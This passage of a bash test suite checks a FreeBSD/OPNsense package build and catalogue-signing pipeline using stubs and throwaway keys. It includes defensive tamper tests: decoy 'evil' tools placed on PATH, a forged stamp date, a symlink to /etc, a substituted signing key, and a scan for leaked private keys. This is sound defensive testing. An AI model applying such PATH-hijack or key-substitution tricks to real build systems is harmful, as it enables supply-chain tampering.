rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
rm "$STUB/immutable/os-vendor-1.0"
cfok os-alpha
expect_eq "not required: a release that is not immutable is carried and listed" \
	"$(grep -c 'immutable=no' "$T/cfw/manifest.carry")" "1"
# the manifest's inputs
expect_fail "manifest.sh without the approved commit" env -u COMMIT bash "$root/scripts/manifest.sh" os-alpha "$T/mo"
expect_fail "manifest.sh with a short commit" env COMMIT=abc123 bash "$root/scripts/manifest.sh" os-alpha "$T/mo"
rm -f "$T/mo/os-alpha-1.1.pkg"
expect_fail "manifest.sh without a built package" env COMMIT=$C40 bash "$S/manifest.sh" os-alpha "$T/mo"
# two served trees (SERVE, a series change): the manifest lists what is carried into each, and
# carry-forward against it fills both
rc 'ABI=FreeBSD:15:amd64' 'SERIES=27.1' 'SERVE=FreeBSD:15:amd64/26.7 FreeBSD:15:amd64/27.1'
reset_stub
rm -rf "$T/livesite"
publish os-alpha-1.0 2026-01-01T00:00:00Z
publish os-alpha-extra-2.0 2026-01-04T00:00:00Z
publish os-vendor-1.0 2026-01-02T00:00:00Z
publish os-vendor-1.0_1 2026-02-01T00:00:00Z
printf 'Built.\n\nseries: 27.1\n\nsha256: %s\n' "$(sum "$STUB/assets/os-vendor-1.0_1/os-vendor-1.0_1.pkg")" >"$STUB/notes/os-vendor-1.0_1"
live -s 26.7 os-alpha-1.0 os-alpha-extra-2.0 os-vendor-1.0
live -s 27.1 os-vendor-1.0_1
mf os-alpha || bad "manifest.sh with two served trees exited non-zero"
expect_eq "manifest: two served trees, the frozen one keeping the built package's last release" "$(cat "$M")" \
	"built os-alpha-1.1.pkg $(sum "$T/mo/os-alpha-1.1.pkg")
carry FreeBSD:15:amd64/26.7 os-alpha-1.0 $(sum "$STUB/assets/os-alpha-1.0/os-alpha-1.0.pkg") immutable=no
carry FreeBSD:15:amd64/26.7 os-alpha-extra-2.0 $(sum "$STUB/assets/os-alpha-extra-2.0/os-alpha-extra-2.0.pkg") immutable=no
carry FreeBSD:15:amd64/26.7 os-vendor-1.0 $(sum "$STUB/assets/os-vendor-1.0/os-vendor-1.0.pkg") immutable=no
carry FreeBSD:15:amd64/27.1 os-vendor-1.0_1 $(sum "$STUB/assets/os-vendor-1.0_1/os-vendor-1.0_1.pkg") immutable=no
commit $C40"
mfcfok "$M"
expect_eq "manifest: carry-forward against it fills both trees" "$(names "$(tree 26.7)")| $(names "$(tree 27.1)")" \
	"os-alpha-1.0.pkg os-alpha-extra-2.0.pkg os-vendor-1.0.pkg | os-vendor-1.0_1.pkg "
LC_ALL=C sort -r "$M" >"$T/m.shuffled"
mfcfok "$T/m.shuffled"
grep -v '27\.1 ' "$M" >"$T/m.drop"
expect_fail "manifest: a manifest without the new tree's line fails" mfcf "$T/m.drop"
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'

# --- newest-release.sh ----------------------------------------------------------
nr() { bash "$root/scripts/newest-release.sh" "$@"; }
reset_stub
publish os-alpha-1.0 2026-01-01T00:00:00Z
publish os-alpha-1.1 2026-01-03T00:00:00Z
publish os-alpha-extra-2.0 2026-01-04T00:00:00Z
expect_eq "newest release" "$(nr os-alpha)" "os-alpha-1.1"
expect_eq "no release" "$(nr os-gamma)" ""
expect_eq "a release without a series line counts as 26.7" "$(nr os-alpha FreeBSD:15:amd64/26.7)" "os-alpha-1.1"
publish os-alpha-1.1_1 2026-01-05T00:00:00Z
printf 'Built from here.\n\nseries: 27.1\n\nsha256: %s\n' "$(sum "$STUB/assets/os-alpha-1.1_1/os-alpha-1.1_1.pkg")" >"$STUB/notes/os-alpha-1.1_1"
expect_eq "newest for 27.1" "$(nr os-alpha FreeBSD:15:amd64/27.1)" "os-alpha-1.1_1"
expect_eq "newest for 26.7 skips the 27.1 build" "$(nr os-alpha FreeBSD:15:amd64/26.7)" "os-alpha-1.1"
expect_eq "newest of any series" "$(nr os-alpha)" "os-alpha-1.1_1"
expect_eq "no release for a series" "$(nr os-alpha-extra FreeBSD:15:amd64/27.1)" ""
publish os-alpha-1.1_2 2026-01-06T00:00:00Z
printf 'Built.\n\nabi: FreeBSD:16:amd64\nseries: 27.1\n\nsha256: %s\n' "$(sum "$STUB/assets/os-alpha-1.1_2/os-alpha-1.1_2.pkg")" >"$STUB/notes/os-alpha-1.1_2"
expect_eq "the ABI counts too: a FreeBSD 16 build is not the FreeBSD 15 27.1 build" "$(nr os-alpha FreeBSD:15:amd64/27.1)" "os-alpha-1.1_1"
expect_eq "newest for the FreeBSD 16 entry" "$(nr os-alpha FreeBSD:16:amd64/27.1)" "os-alpha-1.1_2"
expect_eq "from RELEASES_JSON" "$(RELEASES_JSON='[{"tagName":"os-alpha-9.0","publishedAt":"2026-02-01T00:00:00Z"}]' nr os-alpha)" "os-alpha-9.0"
touch "$STUB/fail_list"
expect_fail "release list unreadable" nr os-alpha
rm "$STUB/fail_list"

# --- build-package.sh and sign-catalogue.sh (VM scripts, stub git/make/pkg) --
# a throwaway signing key (the stub pkg signs with the real openssl), and a second
# one the published public key does not match
openssl genrsa -out "$T/key.pem" 2048 2>/dev/null
openssl rsa -in "$T/key.pem" -pubout -out "$T/pub.pem" 2>/dev/null
openssl genrsa -out "$T/other.pem" 2048 2>/dev/null
# vmdir: a fresh workspace like the VM's, with scripts/, $T/packages.conf and the public key
vmdir() {
	W="$T/vm"
	rm -rf "$W"
	mkdir -p "$W/keys" "$W/vendor/v"
	cp -R "$root/scripts" "$W/"
	cp "$T/packages.conf" "$W/packages.conf"
	printf 'ABI=FreeBSD:15:amd64\nSERIES=26.7\nSERVE=FreeBSD:15:amd64/26.7\nFRAMEWORK=%s\n' "$pin" >"$W/repo.conf"
	cp "$T/pub.pem" "$W/keys/legotypes-pkg-signing.pub"
	trust "$T/pub.pem"
}
# trust <pem>: the fingerprint os-legotypes ships, as clients will check it
trust() {
	mkdir -p "$W/vendor/legotypes/src/etc/pkg/fingerprints/LegoTypes/trusted"
	printf 'function: "sha256"\nfingerprint: "%s"\n' "$(sum "$1")" \
		>"$W/vendor/legotypes/src/etc/pkg/fingerprints/LegoTypes/trusted/test.1"
}
# (STUB_PATH: the PATH the stub pkg runs with, sign-catalogue.sh running it with /usr/bin:/bin)
vm() { (cd "$W" && STUB_PATH="${STUB_PATH:-$PATH}" PATH="$root/tests/stub-vm:$PATH" sh "scripts/$1" "${@:2}"); }
# vmenv VAR=value... -- <script> <args>: vm with those variables exported
vmenv() {
	local a=()
	while [[ $1 != -- ]]; do
		a+=("$1")
		shift
	done
	shift
	(
		export "${a[@]}"
		vm "$@"
	)
}
commit=0123456789abcdef0123456789abcdef01234567

conf 'os-alpha   Org/plugins main     net/alpha yes' \
	'os-vendor  .           main     vendor/v  yes'
vmdir
fwurl=https://github.com/opnsense/plugins.git
fwhead=fedcba9876543210fedcba9876543210fedcba98
# every build, plugin or "." row, is made in the framework at the pin: fetched by SHA, the package
# directory copied in; the stub make records where it ran in $W/make.args.tree
bp() { vmenv UPSTREAM_PHP=85 UPSTREAM_PYTHON=313 "STUB_MAKE_ARGS=$W/make.args" STUB_GIT_DIRS=net/alpha "$@"; }
bp STUB_PKGS=os-alpha-1.1.pkg -- build-package.sh os-alpha >/dev/null
expect_eq "build: one package in out/" "$(names "$W/out")" "build os-alpha-1.1.pkg source "
expect_eq "build: a plugin row builds in the framework at the pin" "$(cat "$W/make.args.tree")" \
	$'https://github.com/opnsense/plugins.git '"$pin"$'\nMk from https://github.com/opnsense/plugins.git '"$pin"$'\nMakefile: yes'
expect_eq "build: source line, plugin row" "$(cat "$W/out/source")" "Built from Org/plugins, net/alpha, commit $commit, in opnsense/plugins $pin."
expect_eq "build: \"commit\" appears once in the plugin row's source line" "$(grep -o 'commit' "$W/out/source" | wc -l | tr -d ' ')" "1"
expect_eq "build: the build environment" "$(cat "$W/out/build")" \
	$'abi: FreeBSD:15:amd64\nseries: 26.7\nfreebsd: 15.1-RELEASE-p3\nphp: 85\npython: 313'
expect_fail "build: no upstream PHP" vmenv UPSTREAM_PYTHON=313 STUB_PKGS=os-alpha-1.1.pkg -- build-package.sh os-alpha
bp STUB_PKGS=os-alpha-1.1.pkg MK_FROM=upstream -- build-package.sh os-alpha >/dev/null
expect_eq "build: MK_FROM=upstream builds in upstream master's head and says so" "$(cat "$W/out/source")" \
	"Built from Org/plugins, net/alpha, commit $commit, in opnsense/plugins master $fwhead (MK_FROM=upstream)."
expect_eq "build: MK_FROM=upstream clones upstream master, not the pin" "$(cat "$W/make.args.tree")" \
	$'https://github.com/opnsense/plugins.git master\nMk from https://github.com/opnsense/plugins.git\nMakefile: yes'
expect_eq "build: \"commit\" appears once under MK_FROM=upstream" "$(grep -o 'commit' "$W/out/source" | wc -l | tr -d ' ')" "1"
expect_fail "build: an unknown MK_FROM" bp STUB_PKGS=os-alpha-1.1.pkg MK_FROM=elsewhere -- build-package.sh os-alpha
expect_fail "build: a -devel package" bp STUB_PKGS=os-alpha-devel-1.1.pkg -- build-package.sh os-alpha
expect_fail "build: two packages" bp "STUB_PKGS=os-alpha-1.1.pkg os-alpha-1.0.pkg" -- build-package.sh os-alpha
expect_fail "build: no package" bp STUB_PKGS= -- build-package.sh os-alpha
expect_fail "build: not in packages.conf" bp STUB_PKGS=os-gamma-1.0.pkg -- build-package.sh os-gamma
err=$(vmenv UPSTREAM_PHP=85 UPSTREAM_PYTHON=313 STUB_PKGS=os-alpha-1.1.pkg -- build-package.sh os-alpha 2>&1 >/dev/null)
expect_eq "build: the plugin repository lacks the package directory: the build's own refusal, one line" \
	"$(printf '%s\n' "$err" | wc -l | tr -d ' ') $(printf '%s' "$err" | grep -c "has no net/alpha at commit $commit")" "1 1"
# a framework that already holds the package directory is refused, not nested into
for mk in '' upstream; do
	err=$(bp STUB_PKGS=os-alpha-1.1.pkg STUB_GIT_FW_DIRS=net/alpha MK_FROM=$mk -- build-package.sh os-alpha 2>&1 >/dev/null)
	expect_eq "build: a framework that already has the package directory is refused (MK_FROM=$mk), one line" \
		"$(printf '%s\n' "$err" | wc -l | tr -d ' ') $(printf '%s' "$err" | grep -c "already has net/alpha")" "1 1"
done
err=$(bp STUB_PKGS=os-vendor-1.0_2.pkg STUB_GIT_FW_DIRS=vendor/v GITHUB_REPOSITORY=Org/repo GITHUB_SHA=feedface -- build-package.sh os-vendor 2>&1 >/dev/null)
expect_eq "build: a framework that already has the \".\" row's directory is refused" \
	"$(printf '%s\n' "$err" | wc -l | tr -d ' ') $(printf '%s' "$err" | grep -c "already has vendor/v")" "1 1"
# a package directory that is, or holds, a symbolic link is refused (no plugin ships one)
for l in net/alpha net/alpha/link; do
	err=$(bp STUB_PKGS=os-alpha-1.1.pkg STUB_GIT_DIRS= STUB_GIT_LINK=$l -- build-package.sh os-alpha 2>&1 >/dev/null)
	expect_eq "build: a plugin directory holding a symbolic link ($l) is refused, one line" \
		"$(printf '%s\n' "$err" | wc -l | tr -d ' ') $(printf '%s' "$err" | grep -c "symbolic link")" "1 1"
done
mkdir -p "$W/vendor/v" && ln -s /etc "$W/vendor/v/link"
err=$(bp STUB_PKGS=os-vendor-1.0_2.pkg GITHUB_REPOSITORY=Org/repo GITHUB_SHA=feedface -- build-package.sh os-vendor 2>&1 >/dev/null)
expect_eq "build: this repository's directory holding a symbolic link is refused, one line" \
	"$(printf '%s\n' "$err" | wc -l | tr -d ' ') $(printf '%s' "$err" | grep -c "symbolic link")" "1 1"
rm "$W/vendor/v/link"
# a find that fails must not read as "no symbolic link"
err=$(bp STUB_PKGS=os-alpha-1.1.pkg STUB_FIND_FAIL=1 -- build-package.sh os-alpha 2>&1 >/dev/null)
expect_eq "build: a failing find on a plugin directory is a refusal, one line" \
	"$(printf '%s\n' "$err" | wc -l | tr -d ' ') $(printf '%s' "$err" | grep -c "cannot look for symbolic links")" "1 1"
err=$(bp STUB_PKGS=os-vendor-1.0_2.pkg STUB_FIND_FAIL=1 GITHUB_REPOSITORY=Org/repo GITHUB_SHA=feedface -- build-package.sh os-vendor 2>&1 >/dev/null)
expect_eq "build: a failing find on this repository's directory is a refusal, one line" \
	"$(printf '%s\n' "$err" | wc -l | tr -d ' ') $(printf '%s' "$err" | grep -c "cannot look for symbolic links")" "1 1"
bp STUB_PKGS=os-vendor-1.0_2.pkg GITHUB_REPOSITORY=Org/repo GITHUB_SHA=feedface -- build-package.sh os-vendor >/dev/null
expect_eq "build: source line, \".\" row" "$(cat "$W/out/source")" \
	"Built from Org/repo, vendor/v, commit abcdef0123456789abcdef0123456789abcdef01 (workflow run at feedface), in opnsense/plugins $pin."
expect_eq "build: \"commit\" appears once in the \".\" row's source line" "$(grep -o 'commit' "$W/out/source" | wc -l | tr -d ' ')" "1"
expect_eq "build: the \".\" row also builds in the framework at the pin" "$(head -n 1 "$W/make.args.tree")" "$fwurl $pin"
bp STUB_PKGS=os-vendor-1.0_2.pkg GITHUB_REPOSITORY=Org/repo GITHUB_SHA=feedface MK_FROM=upstream -- build-package.sh os-vendor >/dev/null
expect_eq "build: the \".\" row under MK_FROM=upstream" "$(cat "$W/out/source")" \
	"Built from Org/repo, vendor/v, commit abcdef0123456789abcdef0123456789abcdef01 (workflow run at feedface), in opnsense/plugins master $fwhead (MK_FROM=upstream)."
err=$(bp STUB_PKGS=os-vendor-1.0_2.pkg GITHUB_REPOSITORY=Org/repo GITHUB_SHA=feedface STUB_GIT_SHALLOW=1 -- build-package.sh os-vendor 2>&1 >/dev/null)
expect_eq "build: this repository's package from a shallow checkout is refused, one line" \
	"$(printf '%s\n' "$err" | wc -l | tr -d ' ') $(printf '%s' "$err" | grep -c 'shallow checkout')" "1 1"
expect_fail "build: this repository's package without GITHUB_SHA" \
	bp STUB_PKGS=os-vendor-1.0_2.pkg GITHUB_REPOSITORY=Org/repo -- build-package.sh os-vendor

# a framework fetch that yields another commit than the pin is refused, in one line naming both
other=$(printf 'f0e1d2c3b4%.0s' 1 2 3 4 | cut -c1-40)
fe=$(bp STUB_PKGS=os-alpha-1.1.pkg "STUB_GIT_FETCH_AS=$other" -- build-package.sh os-alpha 2>&1 >/dev/null)
expect_eq "build: a framework fetch that yields another commit is refused, in one line naming both" \
	"$(printf '%s\n' "$fe" | wc -l | tr -d ' ') $(printf '%s' "$fe" | grep -c "$pin.*$other\|$other.*$pin")" "1 1"
expect_fail "build: a framework fetch that yields another commit exits non-zero" \
	bp STUB_PKGS=os-alpha-1.1.pkg "STUB_GIT_FETCH_AS=$other" -- build-package.sh os-alpha

# the approved commit (second argument): checked out and reachable from main; the stub make records
# its arguments in $W/make.args
ok=$(printf 'a1b2c3d4e5%.0s' 1 2 3 4 | cut -c1-40)
bp STUB_PKGS=os-alpha-1.1.pkg -- build-package.sh os-alpha "$ok" >/dev/null
expect_eq "build commit: the named commit is built" "$(cat "$W/out/source")" "Built from Org/plugins, net/alpha, commit $ok, in opnsense/plugins $pin."
expect_eq "build: PLUGIN_HASH is the source commit's nine digits, with an approved commit (plugin row)" \
	"$(rg -c -w "PLUGIN_HASH=${ok:0:9}" "$W/make.args")" "1"
expect_eq "build: PLUGIN_TREE is the nine digits of the checked-out source commit's root tree (plugin row)" \
	"$(rg -c -x 'PLUGIN_TREE=2b1c0d9e8' "$W/make.args")" "1"
bp STUB_PKGS=os-alpha-1.1.pkg -- build-package.sh os-alpha >/dev/null
expect_eq "build: PLUGIN_HASH is the source commit's nine digits, without an approved commit (plugin row)" \
	"$(rg -c -w "PLUGIN_HASH=${commit:0:9}" "$W/make.args")" "1"
expect_eq "build commit: PLUGIN_DEVEL= is still passed" "$(rg -c -w 'PLUGIN_DEVEL=' "$W/make.args")" "1"
expect_eq "build commit: none given builds the head of main" "$(cat "$W/out/source")" "Built from Org/plugins, net/alpha, commit $commit, in opnsense/plugins $pin."
expect_fail "build: a commit not on main is refused" bp STUB_PKGS=os-alpha-1.1.pkg STUB_GIT_OFF_BRANCH=1 -- build-package.sh os-alpha "$ok"
bp STUB_PKGS=os-alpha-1.1.pkg "STUB_GIT_LOG=$W/git.log" -- build-package.sh os-alpha "$ok" >/dev/null
expect_eq "build: the branch history fetched is main's, into refs/remotes/origin/main" \
	"$(grep -cxF -- 'fetch --quiet --unshallow origin +refs/heads/main:refs/remotes/origin/main' "$W/git.log")" "1"
expect_eq "build: the ancestry check asks about the checked-out commit and origin/main" \
	"$(grep -cxF -- "merge-base --is-ancestor $ok refs/remotes/origin/main" "$W/git.log")" "1"
expect_eq "build: the tree is read from the approved commit in the plugin clone" \
	"$(grep -cxF -- "rev-parse --verify $ok^{tree}" "$W/git.log")" "1"
expect_fail "build: a tree that is not 40 hex digits is refused" \
	bp STUB_PKGS=os-alpha-1.1.pkg STUB_GIT_TREE=abc123 -- build-package.sh os-alpha "$ok"
expect_fail "build commit: checkout lands elsewhere" bp STUB_PKGS=os-alpha-1.1.pkg "STUB_GIT_CHECKOUT_AS=$other" -- build-package.sh os-alpha "$ok"
expect_fail "build commit: not 40 hex digits" bp STUB_PKGS=os-alpha-1.1.pkg -- build-package.sh os-alpha abc123
expect_fail "build commit: upper case" bp STUB_PKGS=os-alpha-1.1.pkg -- build-package.sh os-alpha "$(echo "$ok" | tr a-f A-F)"
expect_fail "build commit: a third argument" bp STUB_PKGS=os-alpha-1.1.pkg -- build-package.sh os-alpha "$ok" extra
expect_fail "build commit: an empty second argument (never the head of main)" bp STUB_PKGS=os-alpha-1.1.pkg -- build-package.sh os-alpha ""
bp STUB_PKGS=os-vendor-1.0_2.pkg GITHUB_REPOSITORY=Org/repo "GITHUB_SHA=$ok" -- build-package.sh os-vendor "$ok" >/dev/null
expect_eq "build: PLUGIN_HASH is the source commit's nine digits, with an approved commit (\".\" row)" \
	"$(rg -c -w "PLUGIN_HASH=${ok:0:9}" "$W/make.args")" "1"
expect_eq "build: PLUGIN_TREE is the nine digits of the run commit's root tree, read in the workspace (\".\" row)" \
	"$(rg -c -x 'PLUGIN_TREE=3c4d5e6f7' "$W/make.args")" "1"
bp STUB_PKGS=os-vendor-1.0_2.pkg GITHUB_REPOSITORY=Org/repo "GITHUB_SHA=$ok" "STUB_GIT_LOG=$W/git-dot.log" -- build-package.sh os-vendor "$ok" >/dev/null
expect_eq "build: the \".\" row's tree is the run commit's" \
	"$(grep -cxF -- "(cwd) rev-parse --verify $ok^{tree}" "$W/git-dot.log")" "1"
expect_eq "build commit: this repository's package keeps PLUGIN_DEVEL=" "$(rg -c -w 'PLUGIN_DEVEL=' "$W/make.args")" "1"
bp STUB_PKGS=os-vendor-1.0_2.pkg GITHUB_REPOSITORY=Org/repo "GITHUB_SHA=$ok" -- build-package.sh os-vendor >/dev/null
expect_eq "build: PLUGIN_HASH is the source commit's nine digits, without an approved commit (\".\" row)" \
	"$(rg -c -w "PLUGIN_HASH=${ok:0:9}" "$W/make.args")" "1"
expect_fail "build commit: this repository's package, commit is not GITHUB_SHA" \
	bp STUB_PKGS=os-vendor-1.0_2.pkg GITHUB_REPOSITORY=Org/repo "GITHUB_SHA=$other" -- build-package.sh os-vendor "$ok"

conf 'os-alpha      Org/plugins br   net/alpha        yes' \
	'os-beta       Org/plugins br   net/beta         no' \
	'os-legotypes  .           main vendor/legotypes yes'
R="site/FreeBSD:15:amd64/26.7/latest"
openssl rsa -in "$T/other.pem" -pubout -out "$T/other.pub" 2>/dev/null
# signdir <carried file...>: out/ holds the built os-legotypes, All/ the carried files
signdir() {
	vmdir
	mkdir -p "$W/out" "$W/$R/All" "$W/.signing"
	echo "built" >"$W/out/os-legotypes-1.0_2.pkg"
	echo "Built from here." >"$W/out/source"
	cp "$T/key.pem" "$W/.signing/key"
	local f
	for f in "$@"; do echo "carried" >"$W/$R/All/$f"; done
}
# sg [VAR=value...]: sign-catalogue.sh as the sign job runs it, with the workflow run's id
run_id=4815162342
sg() { vmenv "GITHUB_RUN_ID=$run_id" "$@" -- sign-catalogue.sh; }
# The stamp is one file: the body lines, the published key byte for byte, and last a line
# "signature: <base64>", the signature over the sha256 hex of every byte before that line.
# stamped <stamp> <public key>: yes if its last line signs everything before it with the key, as
# os-legotypes checks it (checked here independently of scripts/stamp-check.sh), else no
stamped() {
	local n
	n=$(wc -l <"$1" | tr -d ' ')
	sed -n "${n}s/^signature: //p" "$1" | openssl base64 -d -A >"$T/stamp.sigbin" 2>/dev/null
	if head -n "$((n - 1))" "$1" | openssl dgst -sha256 -r | cut -d' ' -f1 | tr -d '\n' |
		openssl dgst -sha256 -verify "$2" -signature "$T/stamp.sigbin" >/dev/null 2>&1; then
		echo yes
	else
		echo no
	fi
}
# fields <stamp>: its first three lines, the date replaced by <UTC> if it is a UTC ISO-8601 time
fields() {
	sed -n '1,3s/^published: [0-9]\{4\}-[0-9]\{2\}-[0-9]\{2\}T[0-9]\{2\}:[0-9]\{2\}:[0-9]\{2\}Z$/published: <UTC>/;1,3p' "$1"
}
# signbody <body> <stamp> [<signing key>]: <stamp> is <body> and its signature line, signed as
# sign-catalogue.sh signs it (RSA PKCS#1 v1.5, so the same bytes give the same signature)
signbody() {
	local s
	s=$(openssl dgst -sha256 -r "$1" | cut -d' ' -f1 | tr -d '\n' | openssl dgst -sha256 -sign "${3:-$T/key.pem}" -binary |
		openssl base64 -A)
	{ cat "$1"; printf 'signature: %s\n' "$s"; } >"$2"
}
# mkstamp <stamp> <ABI/series> [<signing key> [<embedded key>]]: a stamp as sign-catalogue.sh writes
# one, published 2026-10-21T12:00:00Z by run 4815162342
mkstamp() {
	{ printf 'published: 2026-10-21T12:00:00Z\nrun: 4815162342\ntree: %s\n' "$2"; cat "${4:-$T/pub.pem}"; } >"$1.body"
	signbody "$1.body" "$1" "${3:-}"
	rm "$1.body"
}
exists() { if [[ -e $1 ]]; then echo yes; else echo no; fi; }
# norun <command...>: the command with GITHUB_RUN_ID unset (a workflow run sets it)
norun() { (
	unset GITHUB_RUN_ID
	"$@"
); }
signdir os-alpha-1.1.pkg
sg >/dev/null
expect_eq "sign: catalogue written" "$(cat "$W/$R/meta.conf")" "version = 2;"
bsdtar -xf "$W/$R/data.pkg" -C "$T" data.sig
expect_eq "sign: signature not empty" "$([[ -s $T/data.sig ]] && echo yes)" "yes"
expect_eq "sign: the site root serves no bootstrap package" "$(exists "$W/site/os-legotypes.pkg")" "no"
expect_eq "sign: public key published" "$(cat "$W/site/legotypes-pkg-signing.pub")" "$(cat "$T/pub.pem")"
expect_eq "sign: packages.txt names both" "$(grep '^Name' "$W/site/packages.txt" | tr '\n' ' ')" \
	"Name : os-alpha-1.1 Name : os-legotypes-1.0_2 "
expect_eq "sign: the tree has its own packages.txt" "$(cat "$W/$R/packages.txt")" "$(cat "$W/site/packages.txt")"
expect_eq "sign: key removed" "$(names "$W/.signing")" "* "
expect_eq "sign: the stamp names the time, the run and the tree" "$(fields "$W/$R/stamp")" \
	$'published: <UTC>\nrun: 4815162342\ntree: FreeBSD:15:amd64/26.7'
expect_eq "sign: the stamp's key block is the published key, byte for byte" \
	"$(sed -n '4,/^-----END PUBLIC KEY-----$/p' "$W/$R/stamp" | cmp -s - "$T/pub.pem" && echo same)" same
expect_eq "sign: the stamp verifies with the published key" "$(stamped "$W/$R/stamp" "$T/pub.pem")" "yes"
expect_eq "sign: the stamp does not verify with another key" "$(stamped "$W/$R/stamp" "$T/other.pub")" "no"
sed 's/^published: .*/published: 2099-01-01T00:00:00Z/' "$W/$R/stamp" >"$T/forged.stamp"
expect_eq "sign: a stamp given another date does not verify" "$(stamped "$T/forged.stamp" "$T/pub.pem")" "no"
# exactly the body, the key and the signature line, nothing else (the signature is deterministic)
{
	printf 'published: %s\nrun: %s\ntree: %s\n' "$(sed -n '1s/^published: //p' "$W/$R/stamp")" "$run_id" FreeBSD:15:amd64/26.7
	cat "$T/pub.pem"
} >"$T/stamp.body"
signbody "$T/stamp.body" "$T/stamp.expected"
expect_eq "sign: the stamp is the body, the key and one signature line, each LF-terminated" \
	"$(cmp -s "$W/$R/stamp" "$T/stamp.expected" && echo same) $(wc -l <"$W/$R/stamp" | tr -d ' ')" \
	"same $(($(wc -l <"$T/pub.pem") + 4))"
expect_eq "sign: one file, no stamp.sig or stamp.pub beside it" "$(exists "$W/$R/stamp.sig") $(exists "$W/$R/stamp.pub")" "no no"
# the key the stamps embed is the one os-legotypes ships the fingerprint of: sha256 of
# keys/legotypes-pkg-signing.pub, byte for byte as pkg fingerprints a key, is trusted/legotypes.20260926
expect_eq "the published key's sha256 is exactly the trusted fingerprint file" \
	"$(printf 'function: "sha256"\nfingerprint: "%s"\n' "$(sum "$root/keys/legotypes-pkg-signing.pub")")" \
	"$(cat "$root/vendor/legotypes/src/etc/pkg/fingerprints/LegoTypes/trusted/legotypes.20260926")"
expect_eq "the trusted fingerprint file is those two lines exactly" \
	"$(printf 'function: "sha256"\nfingerprint: "%s"\n' "$(sum "$root/keys/legotypes-pkg-signing.pub")" |
		cmp -s - "$root/vendor/legotypes/src/etc/pkg/fingerprints/LegoTypes/trusted/legotypes.20260926" && echo same)" same
# nothing published holds the private key, inside the catalogue archives either, and
# .signing/ is left empty, dot files included
expect_eq "sign: no file under site/ holds a private key" "$(grep -rl 'PRIVATE KEY' "$W/site" "$W/out")" ""
# keyscan: "<n> <hits>", the catalogue archives (data.pkg, packagesite.pkg) of every tree under
# $W/site and how many of them hold a private key
keyscan() {
	local a n=0 hits=0
	for a in "$W"/site/*/*/latest/data.pkg "$W"/site/*/*/latest/packagesite.pkg; do
		[[ -f $a ]] || continue
		n=$((n + 1))
		if bsdtar -xOf "$a" | grep -q 'PRIVATE KEY'; then hits=$((hits + 1)); fi
	done
	echo "$n $hits"
}
expect_eq "sign: no catalogue archive holds a private key" "$(keyscan)" "2 0"
expect_eq "sign: .signing/ holds nothing afterwards" "$(ls -A "$W/.signing")" ""
# the tools are the system's: an openssl, bsdtar or coreutils earlier on PATH (on the runner
# /usr/local/bin comes first) is never run; only pkg comes from PATH or PKG=
mkdir -p "$T/evil"
for t in openssl bsdtar cut tr grep cmp head tail wc date mktemp cp cat rm ls mkdir; do
	# shellcheck disable=SC2016 # $EVIL_RAN belongs to the decoy
	printf '#!/bin/sh\necho %s >>"$EVIL_RAN"\nexit 1\n' "$t" >"$T/evil/$t"
	chmod +x "$T/evil/$t"
done
signdir os-alpha-1.1.pkg
rm -f "$T/evil.ran"
sg "STUB_PATH=$PATH" "PATH=$T/evil:$PATH" "EVIL_RAN=$T/evil.ran" >/dev/null 2>&1
expect_eq "sign: no tool from earlier on PATH is run" "$(sort -u "$T/evil.ran" 2>/dev/null | tr '\n' ' ')" ""
expect_eq "sign: signed with the system's tools" "$(stamped "$W/$R/stamp" "$T/pub.pem")" "yes"
# the published key, the trusted fingerprints, repo.conf and packages.conf are the script's own
# checkout's, never the working directory's (which holds only out/, .signing/ and site/): a working
# directory with another key and a fingerprint for it changes nothing
signdir os-alpha-1.1.pkg
rm -rf "$T/wd"
cp -R "$W" "$T/wd"
cp "$T/other.pub" "$T/wd/keys/legotypes-pkg-signing.pub"
printf 'function: "sha256"\nfingerprint: "%s"\n' "$(sum "$T/other.pub")" \
	>"$T/wd/vendor/legotypes/src/etc/pkg/fingerprints/LegoTypes/trusted/test.1"
(cd "$T/wd" && STUB_PATH="$PATH" PATH="$root/tests/stub-vm:$PATH" GITHUB_RUN_ID=$run_id sh "$W/scripts/sign-catalogue.sh") \
	>/dev/null 2>&1
expect_eq "sign: from another working directory, the key published is the script's checkout's" \
	"$(cat "$T/wd/site/legotypes-pkg-signing.pub" 2>/dev/null)" "$(cat "$T/pub.pem")"
expect_eq "sign: from another working directory, the stamp verifies with the script's checkout's key" \
	"$(stamped "$T/wd/$R/stamp" "$T/pub.pem")" "yes"
signdir os-alpha-1.1.pkg
rm -rf "$T/wd"
cp -R "$W" "$T/wd"
cp "$T/other.pub" "$W/keys/legotypes-pkg-signing.pub"
expect_fail "sign: the script's own checkout's key decides, not the working directory's" \
	sh -c 'cd "$1" && STUB_PATH="$PATH" PATH="$2:$PATH" GITHUB_RUN_ID=1 sh "$3/scripts/sign-catalogue.sh"' _ \
	"$T/wd" "$root/tests/stub-vm" "$W"
signdir os-alpha-1.1.pkg
rm -rf "$T/it's a checkout"
cp -R "$W" "$T/it's a checkout"
(cd "$T/it's a checkout" && STUB_PATH="$PATH" PATH="$root/tests/stub-vm:$PATH" GITHUB_RUN_ID=$run_id \
	sh "$T/it's a checkout/scripts/sign-catalogue.sh") >/dev/null 2>&1
expect_eq "sign: a checkout whose path holds a quote and a space" "$(stamped "$T/it's a checkout/$R/stamp" "$T/pub.pem")" "yes"
sign_here='here=$(dirname "$0")'
sign_pub='PUB=$here/../keys/legotypes-pkg-signing.pub'
sign_trusted='TRUSTED=$here/../vendor/legotypes/src/etc/pkg/fingerprints/LegoTypes/trusted'
expect_eq "sign-catalogue.sh: the script's location, one literal line, no override" \
	"$(anchor "$root/scripts/sign-catalogue.sh" here "$sign_here")" "1 1"
expect_eq "sign-catalogue.sh: the published key from the script's location, one literal line, no override" \
	"$(anchor "$root/scripts/sign-catalogue.sh" PUB "$sign_pub")" "1 1"
expect_eq "sign-catalogue.sh: the trusted fingerprints from the script's location, one literal line, no override" \
	"$(anchor "$root/scripts/sign-catalogue.sh" TRUSTED "$sign_trusted")" "1 1"
# shellcheck disable=SC2016 # the patterns name the script's own text
expect_eq "sign-catalogue.sh: repo.sh and packages.sh from the script's location" \
	"$(grep -c 'sh scripts/' "$root/scripts/sign-catalogue.sh") $(grep -c 'sh "$here/\(repo\|packages\)\.sh"' "$root/scripts/sign-catalogue.sh")" "0 5"
# the signing command signs only a sha256 digest: 64 lowercase hex digits, else it answers nothing
